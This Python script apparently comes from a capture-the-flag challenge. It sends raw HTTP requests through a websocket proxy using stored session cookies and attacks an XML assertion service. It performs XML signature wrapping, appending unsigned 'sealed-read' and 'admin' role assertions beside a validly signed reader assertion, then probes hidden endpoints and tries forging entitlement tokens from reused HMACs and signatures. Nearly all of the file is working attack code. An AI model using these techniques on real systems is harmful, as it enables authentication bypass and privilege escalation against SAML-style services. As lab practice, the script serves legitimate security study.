import asyncio, http.cookiejar, json, os, sys, base64
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                if s:
                    return 0, s
                raise Exception("empty")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    # Get assertion
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    ns_ent = 'urn:archive:entitlements'
    ns_id = 'urn:archive:identity'
    
    # Possibility 1: /recover might just need a valid identity token with sealed-read
    # This exploits the "consumer separation" - /verify produces a token, /recover accepts it
    sealed_xml = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                  f'<Signature Reference="#{aid}">{sig}</Signature>'
                  f'<Assertion><Role>sealed-read</Role></Assertion></Envelope>')
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': sealed_xml})
    sealed_id = json.loads(b)['identity']
    
    # Try using this as the entitlement for /recover
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'entitlement': sealed_id})
    print(f'Recover sealed-read identity: [{s}] {b}')
    
    # Maybe /recover also needs xml field?
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'entitlement': sealed_id, 'xml': f'<Rights xmlns="{ns_ent}"><Right>sealed-read</Right></Rights>'})
    print(f'Recover +xml: [{s}] {b}')
    
    # Maybe /recover needs to be wrapped XML too?
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'xml': sealed_xml})
    print(f'Recover xml=sealed: [{s}] {b}')
    
    # Maybe /recover takes identity field (not entitlement)
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'identity': sealed_id})
    print(f'Recover identity=sealed: [{s}] {b}')
    
    # Let me also check if the server maybe responds differently to /entitle when
    # using the sealed-read identity + specific entitlement xml
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/entitle', {'identity': sealed_id, 'xml': f'<Rights xmlns="{ns_ent}"><Right>sealed-read</Right></Rights>'})
    print(f'Entitle sealed+rights: [{s}] {b}')
    
    # Maybe the entitle takes xml=the full assertion envelope
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/entitle', {'identity': sealed_id, 'xml': sealed_xml})
    print(f'Entitle sealed+envelope: [{s}] {b}')
    
    # What about using just the HMAC as the entitlement?
    sealed_hmac = sealed_id.split('.')[1]
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'entitlement': sealed_hmac})
    print(f'Recover hmac: [{s}] {b}')
    
    # Try ALL endpoints with the admin token
    admin_xml = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                 f'<Signature Reference="#{aid}">{sig}</Signature>'
                 f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': admin_xml})
    admin_id = json.loads(b)['identity']
    
    # Maybe there's an endpoint I haven't tried
    for path in ['/admin', '/token', '/exchange', '/issue', '/grant', '/authorize', '/archive', '/read', '/sealed']:
        await asyncio.sleep(0.5)
        s, b = await do_req('POST', path, {'identity': admin_id})
        if s != 400:
            print(f'POST {path}: [{s}] {b[:200]}')
    
    # Try GET with token in query
    for path in ['/flag', '/recover', '/entitle', '/read']:
        await asyncio.sleep(0.5)
        s, b = await do_req('GET', f'{path}?identity={admin_id}')
        if s != 400:
            print(f'GET {path}?identity: [{s}] {b[:200]}')
    
    print('\nAll additional paths returned 400')
    
    # Last resort: maybe I need to forge an entitlement token
    # The identity token format is: base64(json).hex(hmac)
    # What if the entitlement token uses a DIFFERENT HMAC computation?
    # Like HMAC(key, 'entitlement:' + right) instead of HMAC(key, base64(json))
    # I can try to forge tokens with different formats
    
    # What if the entitlement HMAC is the same as the assertion HMAC?
    # i.e. the assertion signature IS the entitlement token?
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'entitlement': sig})
    print(f'Recover assertion_sig: [{s}] {b}')
    
    # What about base64(entitlement_payload).assertion_sig?
    ent_payload = base64.b64encode(json.dumps({"kind":"entitlement","right":"sealed-read"}).encode()).decode().rstrip('=')
    fake_ent = f'{ent_payload}.{sig}'
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/recover', {'entitlement': fake_ent})
    print(f'Recover forged_ent: [{s}] {b}')

asyncio.run(main())
